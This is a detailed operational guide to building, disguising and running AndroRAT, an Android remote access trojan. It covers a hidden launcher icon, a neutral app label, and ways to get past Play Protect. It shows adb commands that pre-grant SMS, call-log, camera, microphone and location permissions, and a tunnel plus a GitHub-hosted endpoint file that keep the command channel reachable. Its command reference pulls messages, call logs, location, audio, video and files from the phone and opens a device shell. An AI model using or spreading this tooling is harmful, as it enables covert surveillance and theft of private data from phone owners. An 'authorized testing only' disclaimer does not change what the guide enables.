# AndroRAT — Complete Setup Guide for New Users

This guide takes you from a clean machine to a working AndroRAT session (local
WiFi or over the internet) with the web console, including verification steps
and troubleshooting. It assumes no prior setup.

> **Use this only on devices you own or are explicitly authorized to test.**
> The command channel is plaintext and unauthenticated (see the security
> notice in the README). Everything below is for controlled, authorized
> testing and learning.

---

## 0. What you are setting up

```
   ┌──────────────────┐         LAN / WiFi  ──or──  tunnel (bore / pinggy)
   │  Android device  │  ─────────────────────────────────────────────┐
   │  (the APK)       │   phone dials OUT to the endpoint             │
   └──────────────────┘                                               ▼
   ┌──────────────────────────────────────────────────────────────────────┐
   │  Your computer:  listener (androRAT.py --shell)  +  web console      │
   └──────────────────────────────────────────────────────────────────────┘
```

Two pieces:

* **The APK** (Android client) — installed once on the test device.
* **The server** (`androRAT.py`) — runs on your computer; gives you the CLI
  interpreter and the web console.

There is nothing to install on the phone besides the APK. For internet mode
there is one extra tool (a tunnel, `bore`), described in section 5.

---

## 1. Prerequisites

### 1.1 Software (your computer)

| Tool | Version | Needed for | Check with |
|---|---|---|---|
| Python | 3.6+ (3.11 tested) | everything | `python3 --version` |
| Java | 8 (11–17 usually fine) | building the APK (apktool path) | `java -version` |
| git | any recent | cloning the repo | `git --version` |
| bore (optional) | v0.6+ | internet mode with a stable endpoint | `bore --version` |
| Android Studio (optional) | recent | alternative APK build, no Java-8 apktool path | — |
| adb (optional) | any | installing the APK over USB | `adb devices` |

No pip packages are required — the server is pure standard library. (The test
suite needs `pytest` only: `pip3 install pytest`.)

**Per-OS install notes**

* **Ubuntu / Debian / WSL**
  ```bash
  sudo apt update
  sudo apt install -y python3 default-jre git
  ```
* **macOS** (with [Homebrew](https://brew.sh))
  ```bash
  brew install python git
  brew install --cask temurin@8      # Java 8
  ```
* **Windows**
  * Python: open **PowerShell** and run `winget install Python.Python.3.12`
    (or grab the installer from https://www.python.org/downloads/ — tick
    **“Add python.exe to PATH”**).
  * **Use `python`, not `python3`** — on Windows, `python3` is only a
    Microsoft Store stub (“Python was not found…”). If that message appears,
    Python is not installed yet. Verify with `python --version`.
  * Java 8 (for the apktool build): `winget install EclipseAdoptium.Temurin.8.JDK`
    (or https://adoptium.net → Temurin 8 MSI). Verify with `java -version`
    (single dash — Java 8 does not accept `--version`). **If `java` is “not
    recognized” right after installing**, the silent MSI skipped the PATH step —
    the AndroRAT build finds Temurin automatically, or fix it permanently with:
    `winget install --id EclipseAdoptium.Temurin.8.JDK --force --override '/quiet ADDLOCAL=FeatureMain,FeatureEnvironment,FeatureJavaHome'`
  * git: `winget install Git.Git` (or https://git-scm.com/download/win)
  * bore (internet mode): install it straight into the project folder —
    open PowerShell **in the AndroRAT folder** and run:
    ```powershell
    curl.exe -L -o bore.zip https://github.com/ekzhang/bore/releases/download/v0.6.0/bore-v0.6.0-x86_64-pc-windows-msvc.zip
    tar -xf bore.zip
    del bore.zip
    .\bore.exe --version
    ```
    (Both `curl.exe` and `tar` are built into Windows 10.) The tool finds
    `bore.exe` next to the project — no PATH editing needed. **If Windows
    Defender quarantines it** (“Virus detected”), that is a false positive on
    unsigned tunnel binaries — restore it from Windows Security →
    Protection history (official releases only), or temporarily exclude the
    folder from an **admin** PowerShell:
    `Add-MpPreference -ExclusionPath "C:\Users\admin\AndroRAT"` — or skip the
    download entirely with `--tunnel pinggy`, which needs no extra files.
  * Run all commands in **PowerShell**. Every `python3 ...` in this guide is
    `python ...` on Windows.

### 1.2 The test device

* Android **4.1 to 15** (see the support matrix in the README for modern limits:
  background clipboard, hidden IMEI on Android 10+, audio needs Android 8+, …).
* Developer options → **USB debugging** on (for `adb install`), or just a file
  manager to open the APK (enable “install unknown apps”).
* For a clean install later: Settings → Apps → the app → clear data / uninstall.

---

## 2. Get the code

```bash
git clone https://github.com/singhbhatiaryan/AndroRAT.git
cd AndroRAT
```

What matters in the tree:

| Path | What it is |
|---|---|
| `androRAT.py` | CLI entry point (`--build`, `--shell`, `--tunnel`) |
| `utils.py` | protocol server, session loop, APK build |
| `tunnel.py` | bore / pinggy tunnel management |
| `dashboard.py`, `logger.py`, `web/` | web console + event log |
| `Android_Code/` | Android app source (Android Studio project) |
| `Compiled_apk/` | legacy smali snapshot used by the apktool build |
| `Jar_utils/` | prebuilt `apktool.jar` + `sign.jar` (checksums in README) |
| `tests/` | `python3 -m pytest tests/` |
| `Dumps/` | everything received from the device lands here |
| `logs/` | web console / session event logs (`session-*.log`) |

---

## 3. Sanity check (30 seconds)

```bash
python3 -m pytest tests/
```

Expected: `37 passed`. If Python complains about missing `pytest`:

```bash
pip3 install pytest
# on newer Debian/Ubuntu:  pip3 install --break-system-packages pytest
```

---

## 4. Build and install the APK

You need the APK **once per endpoint**: the IP/port (or tunnel endpoint) is
baked in at build time. Rebuild whenever the endpoint changes (or pin the
tunnel port — section 5 — so it never changes).

### 4.1 Path A — one command (apktool; needs Java 8)

**Local WiFi (your LAN IP):**

```bash
# find your LAN IP:  ip addr | grep inet   (Linux)  /  ipconfig  (Windows)
python3 androRAT.py --build -i 192.168.1.5 -p 8000 -o test.apk
```

**Internet (tunnel endpoint):**

```bash
python3 androRAT.py --build --tunnel bore --tunnel-port 41235 -o test.apk
```

Flags:

| Flag | Meaning |
|---|---|
| `-i` / `-p` | IP/hostname and port the phone connects to (required without `--tunnel`) |
| `-o` | output APK name (default `karma.apk`) |
| `--tunnel bore\|pinggy` | build against a public tunnel endpoint instead of `-i` |
| `--tunnel-port` | pin the public port (bore) so the APK survives tunnel restarts |
| `-icon` | show a visible launcher icon (default: hidden icon) |

Success looks like:

```
[INFO] Tunnel [bore] endpoint: bore.pub:41235  ->  127.0.0.1:8000
[....] Building the apk.....
[SUCCESS] Successfully signed the apk test.apk
```

### 4.2 Path B — Android Studio

1. Open the `Android_Code/` folder in Android Studio, let Gradle sync.
2. **Build → Build Bundle(s)/APK(s) → Build APK(s)**.
3. APK lands at `Android_Code/app/build/outputs/apk/debug/app-debug.apk`.

(The Studio project connects to whatever `config` shows in the app — the
apktool path is the one that auto-bakes your endpoint; for Studio builds set
the IP/port in the app source as described in the README.)

### 4.3 Install on the device

**Prep (once per phone):**

1. Enable Developer options: Settings → About phone → tap **Build number** 7
   times (back button → **Developer options** now appears in Settings).
2. Turn on **USB debugging** inside Developer options.
3. Optional, for reliability: Settings → Apps → the app → **Battery →
   Unrestricted** (OEM task killers otherwise kill the background service).

**Over USB (easiest):** install adb if you don't have it
(`winget install Google.PlatformTools`, reopen PowerShell), then:

```powershell
adb devices                    # phone must show up (accept the RSA prompt on the phone)
adb install -r evil.apk
adb shell monkey -p com.example.reverseshell2 1   # launch it once (it has a hidden icon!)
```

**By hand:** copy `evil.apk` to the phone (USB cable drag-and-drop, cloud
drive, messaging app…), tap it in the file manager, allow “install unknown
apps” for that app when prompted, install.

**Then, on the phone — the three gotchas:**

* **"App blocked by Google Play Protect"** on install. That's the reputation
  heuristic (sideloaded + self-signed + sensitive permissions), not a real
  detection. On your own test device: tap **More details → Install anyway**,
  or switch off **Play Store → profile → Play Protect → gear → Scan apps**,
  or just install via `adb install` (usually slips past the dialog).
* **The launcher icon is hidden by default.** Open the app right from the
  installer's “Open” button (or use the `adb shell monkey` line above). If you
  want a normal visible icon, rebuild with the `-icon` flag and reinstall.
* **Open the app once and accept the permission prompts** (phone, SMS,
  storage, camera, microphone as needed) — Android won't grant them
  retroactively.

**Keep the session alive:** the phone dials the tunnel endpoint that was baked
in at build time. Keep the PowerShell (listener + tunnel) running while you
test. If you stop it and come back later, Pinggy's free tier assigns a **new
port** — with `--publish` (§5.4) the installed APK follows the new endpoint
automatically; otherwise rebuild + reinstall so the endpoint matches, then
open the app again.

**Verify:** the listener window prints `Got connection from ('…', …)` and the
web console's status pill turns green.

### 4.4 Modern Android: the “older version” warning & permissions

**What that warning was.** Older builds declared `targetSdkVersion 22`
(2015-era). Android flags such apps at install (“was built by an older version
of Android … try checking for updates”) and Android 14+ can refuse them
entirely. The manifest now declares **minSdk 21 / targetSdk 30** — patched
directly in the compiled binary with `tools/axml_set_sdk.py` and
`tools/axml_edit.py` (the project's apktool setup copies `AndroidManifest.xml`
verbatim; see the script headers).

**What changes on the device:**

* the install warning should be gone on stock Android;
* the app now asks for its **runtime permissions the first time you open it**
  (targetSdk ≥ 23 switches Android from install-time grants to runtime prompts)
  — accept them and it behaves exactly as before.

**Hands-free alternative (pre-grant over adb):**

```powershell
$pkg = "com.example.reverseshell2"
foreach ($p in "READ_PHONE_STATE","READ_SMS","READ_CALL_LOG","READ_EXTERNAL_STORAGE","WRITE_EXTERNAL_STORAGE","CAMERA","RECORD_AUDIO","ACCESS_FINE_LOCATION","ACCESS_COARSE_LOCATION","POST_NOTIFICATIONS","READ_MEDIA_IMAGES","READ_MEDIA_VIDEO","READ_MEDIA_AUDIO") {
  adb shell pm grant $pkg android.permission.$p
}
```

**If the warning still appears:** some OEM installers (Xiaomi/HyperOS,
Samsung) nag at higher thresholds than stock Android — tell us.

The app installs under the on-device label **AndroGuardian** (neutral name;
package unchanged).

**Phase 2 (shipped): targetSdk 30.** Built on the patterns of a shipped
production app's decoded manifest: explicit `android:exported="true"` on the
launcher activity and secret-code receiver (required to install at targetSdk
≥ 31), plus `POST_NOTIFICATIONS`, the `READ_MEDIA_*` trio (Android 13+ scoped
storage for the file payloads), `MANAGE_EXTERNAL_STORAGE`,
`FOREGROUND_SERVICE`, and `QUERY_ALL_PACKAGES` (installed-apps payload). The
first-open prompt list now includes notifications and the photo/video/audio
grants. Verified in the built APK with an independent decoder.

**Command surface (all wired end-to-end):** `deviceInfo`, `camList`,
`takepic <id>`, `screenshot`, `startVideo <id>` / `stopVideo`, `startAudio` /
`stopAudio`, `getSMS <box>` (any Telephony box: inbox, sent, draft, outbox,
failed, queued, …), `getCallLogs`, `getLocation`, `getIP`, `getSimDetails`,
`getClipData`, `getMACAddress`, `shell`, `vibrate <n>`, `clear`, `help`,
`exit`. Argument numbers accept multi-digit values (`vibrate 12` etc.).

`screenshot` uses the bundled screenshotty/MediaProjection library: the OS
shows its capture-consent prompt **on the device** (that is the documented
behavior — the operator cannot silently capture). On a fully hidden install,
Android 10+ may block the consent screen from appearing if the app has no
overlay grant — a one-time grant fixes it permanently:

```powershell
adb shell appops set com.example.reverseshell2 SYSTEM_ALERT_WINDOW allow
```

**Modern-Android command fixes (2026-12-03):** `getCallLogs` no longer uses
the removed-era `managedQuery` on a dead activity (now a plain
`ContentResolver.query` with a safe empty reply); `takepic` failures now send
their end-of-payload sentinel instead of hanging the console; `shell` sends a
proper `SHELL` marker line and the console routes stdin to exactly one reader;
`getClipData` grabs the clipboard from a brief foreground activity (Android
10+ blocks background clipboard reads entirely); and a command that throws
replies `Command failed: ...` instead of silently killing the session.

**Crash diagnostics:** the app now installs an uncaught-exception handler
(`CrashApp`) that writes every fatal stack trace to logcat. If the app ever
misbehaves, capture it with:

```powershell
adb logcat -d AndroidRuntime:E AndroRAT:E *:S
```

and paste the output — it names the exact exception and line.

**Device smoke-test checklist** (report anything odd): install with no
“older version” warning → accept all prompts on first open → `Got connection`
+ green pill → `deviceInfo` → `getSMS` / `getCallLogs` → `getFile` on an
`/sdcard` path and `saveFile` → camera/mic capture → leave it running 10 min
(the foreground notification should stay) → reboot the phone and watch it
reconnect.

**Why 30 and not 33+:** at targetSdk 31+ Android bans starting a foreground
service from the background (`ForegroundServiceStartNotAllowedException`) —
this codebase starts its service from the socket thread and the screen on/off
receivers, so 33 crashes on modern devices. 30 sits above every “old app”
warning threshold and below that enforcement cliff.

**Phase 3 (pending): targetSdk 33–36.** Requires moving the foreground-service
starts into allowed contexts (or exemptions), `foregroundServiceType` on the
services (+ the matching `FOREGROUND_SERVICE_*` type permissions) and other
34+ behavior changes. Those attribute encodings need verified framework
resource IDs before they can be written into the binary manifest, and each
payload change gets the smoke test above.

---

## 5. Run a session

### 5.1 Local WiFi (same network)

```bash
python3 androRAT.py --shell -i 0.0.0.0 -p 8000
```

Within seconds the device connects and the interpreter starts:

```
[INFO] Listening on 0.0.0.0:8000 (plaintext, unauthenticated)
[INFO] Web console at http://127.0.0.1:8787
Got connection from ('192.168.1.23', 51344)  (protocol: v2, model: Pixel 7)
Interpreter:/>
```

Type `deviceInfo`, `help`, or anything from section 7. The listener survives
`exit` — the device reconnects on its own.

### 5.2 Internet / mobile data (any network on the phone)

The phone dials **out** to a public tunnel endpoint, so no ports need opening
anywhere. Recommended setup — **bore with a pinned port**:

```bash
# one-time: install bore (https://github.com/ekzhang/bore releases, or
#            cargo install bore-cli)
python3 androRAT.py --build --tunnel bore --tunnel-port 41235 -o test.apk
# this also starts the tunnel + listener + web console in one step
```

Install `test.apk` on the phone — mobile data, a friend’s WiFi, anywhere. The
phone connects to `bore.pub:41235`; traffic flows through the tunnel to your
machine. Because the port is pinned, the same APK keeps working after you
reboot your machine (as long as that bore.pub port is still free).

Alternatives:

* `--tunnel pinggy` — zero install (stock ssh), but the free tier drops after
  **60 minutes** and gives you a new port each run (rebuild the APK then).
  Two things to know:
  * **Password prompt:** ssh asks `tcp@free.pinggy.io's password:` — type any
    password (e.g. `pinggy`) and press Enter. The free tunnel does not verify
    it, but you must type *something* before the server's ~30-second grace
    timer closes the connection. (On Linux/macOS the tool answers this
    automatically; on Windows it prints a reminder when the prompt appears.)
  * **Skip the prompt with your Pinggy token (recommended):** sign up at
    https://dashboard.pinggy.io → **Manage Tokens** (or use the token shown in
    **Configure Tunnel**), then run
    `python androRAT.py --build --tunnel pinggy --tunnel-token <TOKEN> -o evil.apk`.
    The token logs the tunnel in as you (stable subdomain, dashboard's
    **Active Tunnels** page shows your URL). ssh may still print a password
    prompt on some machines — the tool answers it automatically where it can
    and otherwise prints a reminder to type any password (e.g. `pinggy`).
* Direct `-i <public IP> -p <port>` if your ISP gives you a real public IP
  with port forwarding on the router.

Read the “Understand the exposure” paragraph in the README before internet
mode: the channel is plaintext and unauthenticated.

**How long does a session last?** The APK itself never expires — the *tunnel*
does. Free Pinggy = a 60-minute cap and a **new port every restart**, so after
each expiry you must rebuild + reinstall the APK (the address is baked in).
For uninterrupted, build-once use:

* **bore on a friendly network** — no time limit, and pin the port with
  `--tunnel-port 21000` → the address never changes and the device app
  reconnects automatically after any tunnel restart;
* **same Wi-Fi as the PC** — `--build -i <PC-LAN-IP> -p 8000`, no tunnel at all;
* **Pinggy Pro token** — persistent address *and* port, no 60-minute cap
  (`<token>+tcp@pro.pinggy.io`).
* **better still: §5.4** — with `--publish` the APK follows the endpoint
  automatically, so even free Pinggy's hourly port changes need no rebuild.

### 5.4 One APK for all sessions (remote endpoint config)

The app fetches the **current** endpoint from `tunnel_config.txt` in this
repository at every connection retry (every ~15 s), so an already-installed
APK follows endpoint changes by itself. **Build and install the APK once**;
after that, sessions only *publish* the new endpoint.

**First time (build + publish):**

```powershell
python androRAT.py --build --tunnel pinggy --tunnel-token <TOKEN> --publish -o evil.apk
```

**Every later session (no build, no reinstall — nothing on the phone):**

```powershell
python androRAT.py --shell --tunnel pinggy --tunnel-token <TOKEN> --publish
```

The device reconnects to the new endpoint within ~20 seconds. This works for
*any* endpoint change — free Pinggy's hourly new port, a bore port change, a
hotspot IP change (`--shell -i <new-ip> -p 8000 --publish`), anything.

**How it works:** before every connect the app reads
`https://raw.githubusercontent.com/<owner>/<repo>/master/tunnel_config.txt`
(one `host:port` line; `#` comments ignored) and uses it — falling back to the
build-time endpoint on any failure, so a missing/blank file is safe. `--publish`
writes the file and pushes it to `master`. You can also just edit
`tunnel_config.txt` on github.com in a browser — same effect.

**Caveats:** the file (and the repo) is public — the endpoint is as exposed as
the APK itself (the channel is plaintext; see the README exposure note);
`git push` from your machine must work (GitHub sign-in prompt is fine); the APK
embeds *this* repo's URL, so forks should adjust `config.smali` accordingly.

### 5.3 Web console

**Opening it:** run any server command (`--build --tunnel ...` or
`--shell ...`), watch for the line
`[INFO] Web console at http://127.0.0.1:8787`, and open that URL in your
browser on the same machine. Keep the terminal running — the console lives
while the server does. If Windows Firewall asks on first run, click **Allow**.

Every server run serves the console at `http://127.0.0.1:8787`:

| Tab | What it does |
|---|---|
| Overview | session state, device info, counters, one-click command cards |
| Terminal | live interpreter feed + command bar (shares commands with the CLI) |
| Logs | every event, filter/search/export/clear |
| Errors | grouped issues with counts and first/last seen |
| Dumps | gallery of images, screenshots, audio, video, text |

Useful flags:

```bash
python3 androRAT.py --shell -i 0.0.0.0 -p 8000 \
    --web-port 8787 --web-host 127.0.0.1 --web-token mysecret
```

If you expose the console beyond your machine (`--web-host 0.0.0.0`), **always**
set `--web-token` and open it as `http://<host>:8787/?token=mysecret`.

---

## 6. First-run checklist (did it work?)

1. `python3 -m pytest tests/` → `37 passed`.
2. Build prints `Successfully signed the apk ...`.
3. After opening the app on the phone: the console shows `Got connection from ...`.
4. `deviceInfo` answers with manufacturer/model.
5. `getSMS inbox` writes `Dumps/inbox_<timestamp>.txt`.
6. `screenshot` shows the **system capture-consent prompt on the phone**; on
   accept, `Dumps/Screenshot_<timestamp>.png` appears (and shows in the
   console’s Dumps tab).
7. The web console opens, the status pill turns green, and quick-command
   buttons produce replies.

---

## 7. Command reference

Typed at `Interpreter:/>` (or the web console command bar):

| Command | What it does | Notes |
|---|---|---|
| `deviceInfo` | manufacturer, model, Android release | |
| `getSMS inbox` / `getSMS sent` | SMS boxes → `Dumps/*.txt` | needs SMS permission |
| `getCallLogs` | call history → `Dumps/*.txt` | |
| `getLocation` | GPS/network coordinates | |
| `getIP` / `getMACAddress` | network identifiers | |
| `getSimDetails` | SIM / subscription details | IMEI hidden on Android 10+ |
| `getClipData` | current clipboard text | empty on Android 10+ in background |
| `camList` | list camera IDs | |
| `takepic <id>` | photo from camera `id` (`0` back, `1` front typical) | needs camera permission |
| `screenshot` | screen capture → `Dumps/*.png` | **always prompts on-device** |
| `startVideo <id>` / `stopVideo` | video recording → `Dumps/*.mp4` | needs overlay grant on Android 7+ |
| `startAudio` / `stopAudio` | audio recording → `Dumps/*.m4a` | needs Android 8+ |
| `shell` | interactive device shell | inside it: `getfile <device-path>` pulls a file to `Dumps/`, `putfile <local-path>` uploads to `/sdcard/temp/`, `exit` returns |
| `vibrate <n>` | buzz `n` times | |
| `clear` | clear the console screen | |
| `help` | command list | |
| `exit` | close the session | device reconnects by itself |

---

## 8. Where things land

| Item | Location |
|---|---|
| SMS/call dumps, photos, audio, video, screenshots, files | `Dumps/` |
| Session event log (also shown in the console) | `logs/session-<timestamp>.log` |
| Built APK | repo root (the `-o` name) |
| Commands | CLI and web console share one queue — either can drive the device |

---

## 9. Troubleshooting

| Symptom | Cause | Fix |
|---|---|---|
| `Python was not found; run without arguments to install from the Microsoft Store` (Windows) | Python not installed; `python3` is only a Store stub | install Python (`winget install Python.Python.3.12`), then use `python` not `python3` |
| `Java not installed or found` | no `java` anywhere | install Java 8 (section 1.1); the build auto-finds Temurin/Java/Zulu/Android-Studio installs even when PATH misses them |
| `java` is “not recognized” right after `winget install EclipseAdoptium.Temurin.8.JDK` | silent MSI skipped the PATH feature | nothing to do for AndroRAT (it auto-finds it); to fix `java` in every terminal: rerun `winget install --id EclipseAdoptium.Temurin.8.JDK --force --override '/quiet ADDLOCAL=FeatureMain,FeatureEnvironment,FeatureJavaHome'` and reopen PowerShell |
| `Port must be between 1 and 65535` | missing/bad `-p` | pass `-p 8000` etc. |
| `Address already in use` | port busy | other `-p`, or stop the old run (`Ctrl+C`) |
| `Building Failed` / `Signing Failed` | Java too old/new or truncated jars | use Java 8; verify jar checksums (README) |
| APK installs but no connection | wrong IP baked in; AP isolation; firewall | rebuild with the current IP; use `0.0.0.0` for `--shell`; allow Python through the firewall; some routers isolate WiFi clients |
| `Handshake failed: ... protocol error` | very old prebuilt APK speaking an unknown protocol | rebuild the APK from this version |
| Connection drops on `exit` | normal | the device reconnects; keep `--shell` running |
| `screenshot` saves nothing | consent prompt declined, or Android < 5 | accept the prompt on the device |
| `startAudio` refuses | Android < 8 | expected; the app says so |
| No audio/video file after `stopAudio`/`stopVideo` | OEM task killers / screen off | keep the screen on; whitelist the app in the OEM battery manager (Xiaomi/Huawei/Oppo/…) |
| Web console won’t load | bound to `127.0.0.1`, accessed remotely | `--web-host 0.0.0.0 --web-token <secret>` and use `?token=` |
| `pyngrok not found` / `Run pip3 install -r requirements.txt` | outdated checkout from before the overhaul | `git pull` — the current server is stdlib-only and ngrok support is gone (see the Tunnels section) |
| `bore did not report an endpoint ... could not connect to bore.pub:7835 ... timed out` | firewall/ISP/carrier blocking bore's control port (7835 outbound) — common on office networks AND mobile hotspots | use `--tunnel pinggy` (ssh on port 443, rarely blocked); or skip tunnels: on a hotspot the phone and PC are already on the same LAN — `ipconfig`, then `--build -i <PC's hotspot IP> -p 8000`. A different pinned `--tunnel-port` will NOT help (the control connection is what's blocked). For a permanent fixed address, run your own `bore server` on port 443 (e.g. a VPS) and `bore local 8000 --to <host>:443` + `--build -i <host> -p <port>` |
| "Do I have to rebuild/reinstall the APK after every tunnel restart?" | only if the endpoint is baked in | no — use `--publish` (see §5.4): build once, then each session runs `--shell --tunnel ... --publish` and the installed APK follows the new endpoint automatically within ~20 s |
| `tcp@free.pinggy.io's password:` prompt, then `Connection closed by ... port 443` | the ssh login waits for a password and the server's grace timer (~30s) closed the connection | when the prompt appears, type any password (e.g. `pinggy`) and press Enter — or skip it entirely with `--tunnel-token <TOKEN>` |
| Tunnel starts (`Allocated port ...`) but no `tcp://` URL in the window | the URL line was not captured | read the URL from https://dashboard.pinggy.io → **Active Tunnels** (or rerun the ssh command manually), then `python androRAT.py --build -i <host-from-url> -p <port-from-url> -o evil.apk` and `python androRAT.py --shell -i 0.0.0.0 -p 8000` |
| Where is the web console? | it starts with the server | any server run prints `[INFO] Web console at http://127.0.0.1:8787` — open that URL in a browser (same machine); allow Python through Windows Firewall; use `--web-host 0.0.0.0 --web-token <secret>` to reach it from other devices |
| Tunnel: `Failed - Virus detected` on `bore-*.zip` (Windows) | Defender false positive on unsigned tunnel binaries | Windows Security → Virus & threat protection → **Protection history** → the blocked item → **Actions → Restore** (official `ekzhang/bore` releases only), or skip the download with `--tunnel pinggy` |
| Tunnel: `port already in use` (bore) | pinned public port taken | pick another `--tunnel-port` and rebuild |
| Tunnel: device worked, then died | pinggy’s 60-minute limit | expected on pinggy; switch to bore |
| `putfile`/`getfile` fail on huge files | device-side size guard | expected; the message says so |

---

## 10. Keeping the project fresh

```bash
git pull
python3 -m pytest tests/         # re-verify
```

If you develop the Android sources in `Android_Code/`, the `Compiled_apk`
smali tree (apktool build) is a manually-maintained snapshot — see the TODO
section of the README for regenerating it wholesale.

---

## 11. APK signing & bundles (deep dive)

### Why signing exists

Android refuses to install **any** unsigned package. The signature is the
app's identity:

* **Install check** — the installer verifies the signature before copying
  anything to the device.
* **Update check** — an update must be signed with the **same key** as the
  installed app. Different key = different app → the install fails with a
  signature mismatch and you must uninstall first (losing the app's data).
* **Tamper evidence** — modern signature schemes (v2/v3) sign the whole file,
  so a single flipped byte after signing invalidates it.

Signature schemes you'll see mentioned: **v1** (JAR signing, `META-INF`, since
Android 1.0), **v2/v3** (whole-file, Android 7+/9+ — faster to verify and
tamper-proof), **v4** (adb incremental installs, Android 11+).

### What our build does for you

`python androRAT.py --build ...` runs three steps under the hood:

1. `apktool b Compiled_apk -o evil.apk` — assembles an **unsigned** APK
2. `java -jar Jar_utils/sign.jar -a evil.apk --overwrite` — **signs it in
   place**, ready to install
3. Done — no prompts, no extra tools

`Jar_utils/sign.jar` is Favre's apk-signer CLI 1.2.1 bundling Google's
official `apksig` library: it applies v1+v2 (v3 where applicable) using a
default debug keystore. Its pinned SHA-256 is in the README. The Android
Studio path needs none of this — Gradle signs `app-debug.apk` with the debug
key automatically.

### Verify a signature yourself

```powershell
jarsigner -verify -verbose evil.apk        # v1 check (ships with Java)
```

With Android SDK build-tools installed (Android Studio has them):

```powershell
apksigner verify --print-certs evil.apk    # shows schemes + certificate
```

### Use your own key (release signing)

```powershell
# 1. generate a keystore (keytool ships with Java; asks for a password)
keytool -genkeypair -v -keystore release.jks -alias androrat `
    -keyalg RSA -keysize 2048 -validity 10000

# 2. sign with it (apksigner from Android SDK build-tools)
apksigner sign --ks release.jks --out evil-signed.apk evil.apk
apksigner verify --print-certs evil-signed.apk
```

**Guard that keystore with your life.** If you lose it (or its password), no
future build can ever *update* the installed app — everyone must uninstall
first. Put it somewhere backed up, never in the repo.

### Debug key vs release key

| | Debug key | Release key |
|---|---|---|
| Where | auto-created at `%USERPROFILE%\.android\debug.keystore` | the `release.jks` you make |
| Use | personal test devices (what `--build` uses) | distributing to others, long-lived installs |
| Updates | fine, as long as you keep the same debug keystore | required |

### APK vs AAB (bundle)

* **APK** — the installable package. What sideloading, `adb install`, and this
  project use. Always this for lab/test work.
* **AAB** (Android App Bundle) — the **Google Play upload format only**. It is
  NOT installable; Play re-signs it (Play App Signing) and generates per-device
  APK sets from it. To produce one: Android Studio → **Build → Generate Signed
  Bundle / APK → Android App Bundle** → pick/create your keystore → output
  lands at `Android_Code/app/release/app-release.aab`. The keystore rules above
  apply identically.

### Order matters (for manual workflows)

build → **zipalign** → **sign LAST**. Signature schemes cover the exact file
bytes — anything that touches the file after signing breaks the signature.
Both `apksigner` and our `sign.jar` handle alignment internally when they sign.

## 12. Responsible use

* Test only devices you own or are explicitly authorized to test.
* Prefer local WiFi; if you use tunnels, pin the port, use `--web-token`, and
  remember the channel is **plaintext** — do not push sensitive data through
  it on untrusted networks.
* Known roadmap items (see README TODO): authenticated/encrypted transport,
  HTTP/WS transport (which also unlocks zrok/Cloudflare tunnels),
  targetSdk 33+ modernization, multi-client.
